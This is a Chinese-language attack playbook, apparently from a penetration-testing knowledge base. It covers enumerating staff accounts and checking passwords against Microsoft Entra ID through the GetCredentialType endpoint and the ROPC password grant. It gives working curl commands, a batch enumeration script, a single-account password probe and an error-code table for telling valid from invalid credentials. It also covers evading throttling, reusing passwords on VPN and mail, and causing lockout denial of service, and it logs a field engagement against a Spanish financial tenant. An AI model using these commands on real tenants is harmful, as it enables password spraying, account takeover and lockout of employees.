# Entra ID 公开客户端 ROPC：在线口令 oracle + 员工账号枚举

## 0. 适用面与前置

- 目标使用 **Entra ID（Azure AD）** 做员工 / 后台 SSO。
- 能从目标 SSO 登录页（302 Location）或前端 bundle 里拿到 **client_id**（36 位 GUID）。
- 该 client 是 **public client**（无 client_secret），且租户未禁用 **ROPC password grant**。
- 目标邮箱域已在租户中验证（userrealm 返回 Managed 或 Federated）。
- 全程只需匿名访问 `login.microsoftonline.com`，不需要目标站点任何凭据或 Cookie。

> 典型场景：`https://<app>/admin/login` 一跳转就是
> `https://login.microsoftonline.com/<tenant_id>/oauth2/v2.0/authorize?client_id=<guid>&...`

## 1. 取租户 / 域信息

```bash
curl -sS --noproxy '*' \
  "https://login.microsoftonline.com/common/userrealm/<user>@<domain>?api-version=2.1"
```

判据：返回 JSON 含

- `"NameSpaceType":"Managed"`（或 `Federated`）→ 域已托管在 Entra
- `"FederationBrandName"` / `"DomainName"` → 确认归属租户与品牌

若返回 `NameSpaceType=Unknown` / `AADSTS90002`，说明域不在该租户，换域或换 tenant。

## 2. 取 client_id / tenant_id

```bash
# 方式 A：SSO 登录页的 302 Location
curl -sSI --noproxy '*' "https://<app-host>/admin/login" | grep -i '^location:'

# 方式 B：前端 bundle（SPA 后台常见）
curl -sS --noproxy '*' "https://<app-host>/assets/index-<hash>.js" \
  | grep -oE 'client_id=[0-9a-fA-F-]{36}' | sort -u
```

## 3. 账号存在性 oracle（零锁定风险，先跑这步）

```bash
curl -sS --noproxy '*' \
  -X POST 'https://login.microsoftonline.com/common/GetCredentialType?mkt=es-AR' \
  -H 'Content-Type: application/json' \
  -d '{"username":"<user>@<domain>","isOtherIdpSupported":true,"checkPhones":false,"isRemoteNGCSupported":true,"isCookieBannerShown":false,"isFidoSupported":true,"originalRequest":"","country":"AR","forceotclogin":false,"otcloginflow":"","isAccessPassSupported":true}'
```

判据（响应体中的字段）：

| IfExistsResult | 含义 |
|---|---|
| `0` | 账号存在 |
| `1` | 账号不存在 |
| 其他（如 5/6） | 有节流/异常，先降速重试再判 |

`ThrottleStatus` / `Credentials` 等字段可辅助判断是否被限速。**该接口不校验口令，不会锁定账号**，适合先建立员工名单。

> **必须先看 `EstsProperties.DomainType`**：
> - `1`（Managed）→ 上表成立，GCT 可用作零风险存在性枚举。
> - `4`（Federated，口令在本地 ADFS）→ `IfExistsResult` 恒为 `0`，`Credentials.PrefCredential=4` 且带 `FederationRedirectUrl`；真实 UPN 与随机虚构 UPN 回包完全一致，**本表判据失效**。此时只能改用第 4 节 ROPC 端点分真假，见第 8 节。

## 4. ROPC 是否开启 + 口令 oracle

```bash
curl -sS --noproxy '*' -w '\nHTTP:%{http_code}\n' \
  -X POST "https://login.microsoftonline.com/<tenant_id>/oauth2/v2.0/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=password' \
  --data-urlencode 'client_id=<client_id>' \
  --data-urlencode 'scope=openid profile' \
  --data-urlencode 'username=<user>@<domain>' \
  --data-urlencode 'password=<候选口令>'
```

### 错误码判定表

| error_codes | 含义 | 结论 |
|---|---|---|
| `50034` | 用户不存在于该目录 | grant 被接受（已进入目录查询），账号不存在 |
| `50126` | 用户名或口令无效 | **Managed 域**：真实账号 + 口令校验实际执行 → 在线口令 oracle；**联邦域（DomainType=4）**：仅表示账号存在，云端不比对口令（见第 8 节） |
| `50053` | 账号已锁定 / 出口 IP 级限速 | 账号存在且当前处于锁定态（阈值可被外部耗尽）；先换出口复核，见 kb 1021 |
| `50076` | 需要 MFA | **口令正确**，仅被 MFA 拦住（重大命中信号，仅 Managed 域可出现） |
| `50055` | 口令已过期 | 账号存在，口令曾正确 |
| `50057` | 账号被禁用 | 账号存在 |
| `70003` / `7000218` / `unauthorized_client` | ROPC 未启用 / 该 client 不允许 password 流 | **此路判死，改用交互登录或其它流程** |

关键区分：**只要错误码落在 50034/50126/50053 这些「目录/凭据层」而不是 70003 系列，就说明 ROPC 确实开着**。

## 5. 批量脚本

```bash
#!/usr/bin/env bash
# entra_ropc_enum.sh
# 用法: ./entra_ropc_enum.sh <tenant_id> <client_id> <domain> users.txt
set -u
TENANT="$1"; CLIENT="$2"; DOMAIN="$3"; LIST="$4"
TOKEN="https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token"

while read -r user; do
  [ -z "$user" ] && continue
  mail="$user@$DOMAIN"

  # a) 先判存在性（无锁定风险）
  gct=$(curl -sS --noproxy '*' -m 20 \
    -X POST 'https://login.microsoftonline.com/common/GetCredentialType?mkt=es-AR' \
    -H 'Content-Type: application/json' \
    -d "{\"username\":\"$mail\",\"isOtherIdpSupported\":true,\"checkPhones\":false,\"isRemoteNGCSupported\":true,\"isCookieBannerShown\":false,\"isFidoSupported\":true,\"originalRequest\":\"\",\"country\":\"AR\",\"forceotclogin\":false,\"otcloginflow\":\"\",\"isAccessPassSupported\":true}")
  exists=$(printf '%s' "$gct" | grep -o '"IfExistsResult":[0-9-]*' | cut -d: -f2)
  dtype=$(printf '%s' "$gct" | grep -o '"DomainType":[0-9]*' | cut -d: -f2)
  echo "$mail DomainType=${dtype:-?} IfExistsResult=${exists:-?}"
  # DomainType=4（联邦）：GCT 无差分，直接落到下面 ROPC 单发分真假
  [ "${dtype:-}" = "4" ] && { echo "  federated -> 用 token 端点 50034/50126 分真假"; }
  [ "${dtype:-1}" != "4" ] && [ "${exists:-1}" != "0" ] && { sleep 1; continue; }

  sleep 8   # 单账号低频，避免触发智能锁定
done < "$LIST"
```

单点口令验证（对单个已确认存在的账号）：

```bash
./entra_ropc_probe() {
  curl -sS --noproxy '*' -m 20 \
    -X POST "https://login.microsoftonline.com/$1/oauth2/v2.0/token" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode 'grant_type=password' \
    --data-urlencode "client_id=$2" \
    --data-urlencode 'scope=openid profile' \
    --data-urlencode "username=$3" \
    --data-urlencode "password=$4"
}
```

## 6. 影响链（拿到口令之后）

1. `grant_type=password` 成功 → 直接返回 `access_token` / `id_token` / `refresh_token`（scope 决定资源）。
2. 若目标应用走 OIDC 授权码流，可把该会话用于交互登录，或利用 `prompt=none` 静默流程换 code 进入后台。
3. `50076`（需 MFA）虽拿不到 token，但已证明口令正确；此时口令本身可复用到 VPN / 邮箱 / 其它未开 MFA 的系统。
4. `50053` 已锁定说明攻击者或自动化已在使用该面，同时**外部可耗尽真实员工账号的锁定阈值**（针对员工账号的锁定 DoS）。

## 7. 失败时的常见原因

- **用错租户**：`common` 端点对某些 ROPC 场景会拒绝，优先用 tenant_id。
- **scope 不合法**：`scope=openid profile` 最稳；写资源 scope（如 `https://graph.microsoft.com/.default`）时需该 client 有权限，否则报 `AADSTS65001`。
- **client 是 confidential**：需要 client_secret，只给 client_id 会报 `7000218`（public client flow disabled）。
- **域被联邦**：`NameSpaceType=Federated` / `DomainType=4` 时密码在本地 AD FS，ROPC 只会回笼统 `50126`，**别把它当成口令 oracle 去喷洒**，见第 8 节。
- **代理污染**：本机有 HTTP 代理时必须 `--noproxy '*'`，否则可能拿到代理错误页/假响应。
- **被限速**：批量过快会触发 Entra 节流（GetCredentialType 返回非 0 的 IfExistsResult 或 429），降速重试。
- **锁定不可逆**：智能锁定默认仅需约 10 次失败即锁，做任何口令点验前先确认可以接受把账号锁死的后果。

## 8. 联邦域（DomainType=4）例外：只有存在性 oracle，没有口令 oracle

2026-11-12，task#7 / finding_id=1105（verdict=verified / status=confirmed）。
某西班牙金融租户 `<TENANT_ID>`，`<CORP>` 域 **DomainType=4**，联邦到 `<ADFS_HOST>/adfs/ls`（交互登录被重定向到本地 ADFS）。
出口 region-ES 住宅代理，curl_cffi impersonate=chrome131，随机 session、≤1 req/2.5s，全程只读。

### 8.1 GCT 在联邦域下无存在性差分（判据失效）

```http
POST https://login.microsoftonline.com/common/GetCredentialType?mkt=es-ES HTTP/1.1
Content-Type: application/json

{"Username":"<real_user>@<CORP>","IsOtherIdpSupported":true,"CheckPhones":false,"IsRemoteNGCSupported":true,"IsCookieBannerShown":false,"IsFidoSupported":true,"originalRequest":"","country":"ES"}

HTTP/1.1 200
{"IfExistsResult":0,
 "Credentials":{"PrefCredential":4,
   "FederationRedirectUrl":"https://<ADFS_HOST>/adfs/ls/?username=<user>%40<CORP>&wa=wsignin1.0&wtrealm=urn%3afederation%3aMicrosoftOnline"},
 "EstsProperties":{"DomainType":4}}
```

随机虚构 `zz9q7x2vnonexistent@<CORP>` 回**完全相同的** `DomainType=4 / FederationRedirectUrl 形态 / IfExistsResult=0`。
→ 第 3 节的 `IfExistsResult` 判据在 `DomainType=4` 下恒为 0，**不能**据此认定账号存在。

### 8.2 ROPC token 端点仍能分真假 → 唯一可用的存在性 oracle

```http
POST https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=password&client_id=04b07795-8ddb-461a-bbee-02f9e1bf7b46
&scope=openid%20profile%20offline_access
&username=<user>%40<CORP>&password=<任意候选口令>

# 不存在的 UPN
HTTP/1.1 400
{"error":"invalid_grant","error_codes":[50034],
 "error_description":"AADSTS50034: The user account {EUII Hidden} does not exist in the <TENANT_ID> directory..."}

# 存在的员工 UPN
HTTP/1.1 400
{"error":"invalid_grant","error_codes":[50126],
 "error_description":"AADSTS50126: Error validating credentials due to invalid username or password..."}
```

实测样本：4/4 随机虚构地址 + 8 个「首字母+姓」派生但不存在的 UPN → 全部 `50034`；
24 个真实员工 UPN → 全部 `50126`。零 token、零 `50076`、零 `50053`。
→ 稳定真假分叉 = **零凭据用户存在性 oracle**，可直接校验候选名单里哪些是真登录名，
提升后续针对 GitLab / ADFS / VPN 等外网入口的喷洒精度（名单生产，不是取口令）。

### 8.3 关键陷阱：联邦域 50126 ≠ 口令校验执行过

- 联邦用户的口令在本地 ADFS，云端 password grant **不做真实比对**，对存在账号恒回笼统 `50126`。
- 实测 76 次尝试（26 个真实 UPN × 1 组定制口令 + 10 个已验证 UPN × 第 2 组口令 + 3 个服务邮箱各 1 次）
  全部 `[50126]`，**0 个 access_token、0 个 `50076`、0 个 `50053`**；
  同账号重复尝试错误码完全不变 → 该形态下**不存在云端口令 oracle**，喷洒无意义。
- 要真正验口令，必须打 `<ADFS_HOST>/adfs/ls` 的交互登录（另起条目/另做频控评估）。

### 8.4 顺带对照：Managed 命名空间没有可登录账号

`@<CORP>.mail.onmicrosoft.com`（DomainType=3 Managed）抽样 28 个员工主 SMTP 作为登录名，
`IfExistsResult` **全为 1**（该命名空间内无可登录用户），随机名亦为 1。
→ 云端没有可喷的托管口令账号，别在这个命名空间上建字典。

### 8.5 复现判据

| 现象 | 结论 |
|---|---|
| GCT 对真实与虚构 UPN 回包逐字段一致、`DomainType=4` | 联邦域，GCT 枚举失效 |
| 虚构 UPN → `[50034]`，真实 UPN → `[50126]` | 存在性 oracle 成立（唯一可用通道） |
| 同一真实 UPN 换多组口令仍恒 `[50126]`、无 `50076`/`50053`/token | 联邦域无口令校验 → **不是**口令 oracle，停止喷洒 |
| 出现 `[50076]` | 说明该账号走的是云端托管口令（Managed），口令已正确 |
| 回 `70003`/`7000218` | 租户禁了 ROPC 或 client 非 public，本路判死 |